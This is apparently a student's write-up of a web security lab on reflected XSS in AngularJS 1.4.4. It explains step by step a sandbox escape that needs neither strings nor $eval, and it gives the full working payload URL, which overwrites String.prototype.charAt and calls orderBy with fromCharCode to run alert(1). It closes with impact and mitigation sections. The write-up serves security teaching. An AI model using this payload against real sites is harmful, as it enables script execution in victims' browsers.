# Lab 13: Reflected XSS with AngularJS Sandbox Escape Without Strings

![Difficulty](https://img.shields.io/badge/Difficulty-Expert-orange?style=flat-square)
![Status](https://img.shields.io/badge/Status-Solved-brightgreen?style=flat-square)
![Vulnerability](https://img.shields.io/badge/Vulnerability-Reflected%20XSS-red?style=flat-square)
![Technology](https://img.shields.io/badge/Technology-AngularJS%201.4.4-yellow?style=flat-square)

## 1. Lab Overview

This lab demonstrates a Reflected Cross-Site Scripting (XSS) vulnerability involving AngularJS 1.4.4.

The application uses AngularJS to process and display search-related information. However, attacker-controlled input can interact with AngularJS expressions, creating an opportunity for Client-Side Template Injection (CSTI).

AngularJS historically included a sandbox mechanism intended to restrict potentially dangerous JavaScript operations. However, this sandbox was not designed to be a reliable security boundary and can be bypassed.

This lab introduces additional restrictions:

- The `$eval` function cannot be used.
- String literals cannot be used in AngularJS expressions.
- The AngularJS sandbox must be bypassed.
- The final objective is to execute `alert(1)`.

The challenge was to construct an expression that bypasses AngularJS sandbox validation and executes JavaScript without relying on quotation marks or `$eval`.

## 2. Identifying the Vulnerable Application

During reconnaissance, I inspected the application's response and identified that it was using AngularJS version 1.4.4.

The application loaded the following JavaScript library:

```html
<script src="/resources/js/angular_1-4-4.js"></script>
```

I then examined the AngularJS controller responsible for processing the search value.

### Screenshot 01 — AngularJS Controller

![AngularJS controller and vulnerable expression processing](screenshots/01-angularjs-controller.png)

The relevant JavaScript code was:

```javascript
angular.module('labApp', []).controller('vulnCtrl', function($scope, $parse) {
    $scope.query = {};
    var key = 'search';
    $scope.query[key] = '{{7*7}}';
    $scope.value = $parse(key)($scope.query);
});
```

The HTML displayed the resulting value using:

```html
<h1 ng-controller=vulnCtrl>
    0 search results for {{value}}
</h1>
```

### Understanding the Important Statements

**A. Creating an object**

```javascript
$scope.query = {};
```

This creates an empty JavaScript object named `query`.

**B. Defining a property**

```javascript
var key = 'search';
$scope.query[key] = '{{7*7}}';
```

The variable `key` contains the property name `search`.

The application then assigns the value `{{7*7}}` to that property.

Conceptually, the object becomes:

```javascript
$scope.query = {
    search: '{{7*7}}'
};
```

**C. Parsing and retrieving the property**

```javascript
$scope.value = $parse(key)($scope.query);
```

Here, `$parse(key)` parses the expression `search` and returns a function.

Calling that function with `$scope.query` retrieves the value of its `search` property.

Therefore:

```javascript
$scope.value = '{{7*7}}';
```

This helped establish how the application processes its data and displays it through AngularJS.

## 3. Understanding the AngularJS Sandbox

AngularJS historically used a sandbox to restrict potentially dangerous operations inside expressions.

Some of the internal mechanisms involved include:

| Function | Purpose |
|---|---|
| `ensureSafeObject()` | Checks whether an object is potentially dangerous. |
| `ensureSafeMemberName()` | Restricts access to dangerous property names. |
| `ensureSafeFunction()` | Restricts potentially dangerous function operations. |

The sandbox attempts to identify unsafe JavaScript operations before allowing AngularJS expressions to execute.

However, its validation logic could be manipulated.

The important discovery in this lab was that the exploit could interfere with AngularJS identifier validation by modifying JavaScript's `String.prototype.charAt()` method.

## 4. Understanding the First Part of the Sandbox Escape

The first part of the exploit is:

```javascript
toString().constructor.prototype.charAt=[].join;
```

This expression looks unusual, so it is important to understand each component.

### A. `toString()`

JavaScript provides a `toString()` method that converts a value into its string representation.

For example:

```javascript
(123).toString()
```

Returns:

```text
"123"
```

In this exploit, `toString()` provides a way to obtain a string without writing a string literal.

### B. `.constructor`

JavaScript objects have a `constructor` property that references the function used to construct them.

For example:

```javascript
"hello".constructor
```

References the `String` constructor.

This allows the exploit to access the String constructor without explicitly writing the word `String`.

### C. `.prototype`

A prototype contains methods and properties shared by instances of a particular object type.

Therefore:

```javascript
toString().constructor.prototype
```

Provides access to the String prototype.

### D. `.charAt`

The `charAt()` method normally retrieves a character at a specified position.

For example:

```javascript
"hello".charAt(1)
```

Returns:

```text
e
```

AngularJS uses character-processing logic when validating identifiers.

### E. `[].join`

An empty array can be created without using string literals:

```javascript
[]
```

The `join()` method converts an array into a string by joining its elements.

### F. Replacing `charAt()` with `join()`

The complete assignment is:

```javascript
toString().constructor.prototype.charAt=[].join;
```

This replaces the normal `charAt()` method with the array's `join()` method.

AngularJS uses `charAt()` during identifier validation. Its `isIdent()` function checks whether characters are valid JavaScript identifier characters.

By modifying `charAt()`, the exploit changes the behavior of this validation process.

Instead of returning an individual character, the modified method returns a joined string. This interferes with the sandbox's character-by-character checks.

**Result:** The modification interferes with AngularJS sandbox validation and allows expressions that would normally be rejected to proceed.

## 5. Understanding Why `$eval` Is Not Required

A conventional AngularJS sandbox escape might use:

```javascript
$eval('x=alert(1)')
```

However, this lab specifically prevents the use of `$eval` and string literals.

The technique used here relies on the AngularJS `orderBy` filter as an alternative expression-processing mechanism.

The general syntax is:

```angular
[123] | orderBy:'Some expression'
```

Understanding the syntax:

| Component | Purpose |
|---|---|
| `[123]` | The array passed to the filter. |
| `|` | AngularJS filter operator. |
| `orderBy` | The filter used to sort an array. |
| `:` | Separates the filter name from its argument. |
| Expression | Determines the sorting key. |

Although `orderBy` is normally used for sorting, it accepts an expression and processes it using AngularJS's expression parser.

This makes it useful when `$eval` is unavailable.

## 6. Understanding How to Create Strings Without Quotes

The lab does not allow ordinary string literals.

For example, these are unavailable:

```javascript
'alert(1)'
```

```javascript
"alert(1)"
```

However, JavaScript provides:

```javascript
String.fromCharCode()
```

This method creates a string from numerical character codes.

For example:

```javascript
String.fromCharCode(65, 66, 67)
```

Produces:

```text
ABC
```

The relevant character codes for this exploit are:

| Character | Character code |
|---|---:|
| `x` | 120 |
| `=` | 61 |
| `a` | 97 |
| `l` | 108 |
| `e` | 101 |
| `r` | 114 |
| `t` | 116 |
| `(` | 40 |
| `1` | 49 |
| `)` | 41 |

Therefore:

```javascript
String.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

Generates:

```javascript
x=alert(1)
```

But the lab restricts direct access to the `String` constructor.

We can obtain it through:

```javascript
toString().constructor
```

Therefore, the exploit uses:

```javascript
toString().constructor.fromCharCode(...)
```

This constructs the required expression without quotation marks.

## 7. Complete Exploit Payload

The complete payload combines the prototype modification with the `orderBy` expression.

Replace `YOUR-LAB-ID` with your actual lab identifier.

### Payload URL

```text
https://YOUR-LAB-ID.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
```

### Payload Breakdown

The exploit contains two important parts.

**Part 1 — Modify the String prototype**

```javascript
toString().constructor.prototype.charAt=[].join;
```

Purpose:

1. Access the String constructor without using a string literal.
2. Access its prototype.
3. Replace `charAt()` with `[].join`.
4. Interfere with AngularJS identifier validation.
5. Bypass the sandbox restrictions.

**Part 2 — Process the expression using `orderBy`**

```javascript
[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)
```

Purpose:

1. Create an array containing `1`.
2. Pass the array to the `orderBy` filter.
3. Use `toString().constructor` to access the String constructor.
4. Call `fromCharCode()` to construct `x=alert(1)`.
5. Let AngularJS process the generated expression through the filter.

The resulting expression is:

```javascript
x=alert(1)
```

Because the `charAt()` modification has interfered with the sandbox's identifier validation, AngularJS permits the expression to execute.

The browser then executes:

```javascript
alert(1)
```

The alert demonstrates successful JavaScript execution.

## 8. Understanding the Entire Attack Flow

The exploit follows this sequence:

```text
Attacker crafts a malicious URL
              |
              v
Application processes the request
              |
              v
AngularJS processes the injected expressions
              |
              v
toString().constructor
              |
              v
Access String.prototype
              |
              v
Replace charAt() with [].join
              |
              v
AngularJS sandbox validation is manipulated
              |
              v
Pass an expression to orderBy
              |
              v
Use fromCharCode() to generate x=alert(1)
              |
              v
AngularJS processes the generated expression
              |
              v
Sandbox escape succeeds
              |
              v
          alert(1) executes
```

## 9. Why This Vulnerability Exists

The vulnerability exists because the application allows attacker-controlled data to influence AngularJS expression processing.

The application relies on an old AngularJS sandbox to restrict potentially dangerous operations.

However, the sandbox was not designed to provide a reliable security boundary. Its validation logic can be manipulated through JavaScript prototype modification.

The application also allows expression-processing mechanisms to handle attacker-controlled expressions.

Combining these weaknesses makes it possible to execute JavaScript in the browser.

## 10. Security Impact

A successful AngularJS sandbox escape can result in arbitrary JavaScript execution within the vulnerable application's origin.

Depending on the application's functionality and security controls, an attacker may be able to:

- Access sensitive information available to the page.
- Read data from same-origin application endpoints.
- Perform authenticated actions as the victim.
- Modify page content.
- Interact with application functionality on behalf of the victim.
- Potentially access session-related information exposed to JavaScript.

The exact impact depends on the application's implementation and browser security controls.

## 11. Mitigation

The following measures help prevent this vulnerability:

**1. Avoid embedding untrusted input into AngularJS templates.**

Never allow user-controlled input to become executable AngularJS expressions.

**2. Use safe output handling.**

Treat user input as data, not as executable template content.

**3. Upgrade AngularJS.**

Avoid obsolete AngularJS versions. The AngularJS sandbox was removed in version 1.6, although upgrading alone does not eliminate client-side template injection vulnerabilities.

**4. Avoid dynamic expression evaluation.**

Do not pass untrusted input into `$parse`, `$eval`, or other expression-evaluation mechanisms.

**5. Apply Content Security Policy (CSP).**

A properly configured CSP can reduce the impact of certain XSS attacks, although it should not be treated as a replacement for fixing the underlying injection vulnerability.

## 12. Key Learning Outcomes

Through this lab, I learned:

1. How AngularJS Client-Side Template Injection works.
2. How AngularJS expressions are processed.
3. How the AngularJS sandbox attempts to restrict dangerous JavaScript operations.
4. How `toString()` and `constructor` can provide access to JavaScript constructors without string literals.
5. How JavaScript prototypes can be modified.
6. How replacing `String.prototype.charAt()` with `[].join` interferes with AngularJS sandbox validation.
7. How the `orderBy` filter can be used as an alternative expression-processing mechanism when `$eval` is unavailable.
8. How `String.fromCharCode()` can generate strings from numerical character codes.
9. How multiple JavaScript features can be combined to construct an AngularJS sandbox escape.

## Final Takeaway

This lab demonstrates that AngularJS's historical sandbox should never be considered a security boundary.

By manipulating `String.prototype.charAt()`, using the `orderBy` filter, and generating JavaScript through `fromCharCode()`, it is possible to bypass the sandbox and execute JavaScript without using `$eval` or string literals.

The most important lesson is to understand how the application processes user-controlled expressions and why client-side sandboxing cannot replace proper input handling and secure application design.
